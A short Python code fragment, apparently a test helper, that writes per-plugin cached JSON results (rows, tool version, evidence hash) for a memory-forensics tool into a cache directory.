    for plugin, rows in rows_by_plugin.items():
        payload = {"plugin": plugin, "ok": True, "rows": rows, "vol_version": version,
                   "evidence_sha256": evidence_sha256, "duration_ms": 5}
        (cache_dir / f"{safe_ver}__{plugin}.json").write_text(json.dumps(payload), encoding="utf-8")
    return cache_dir
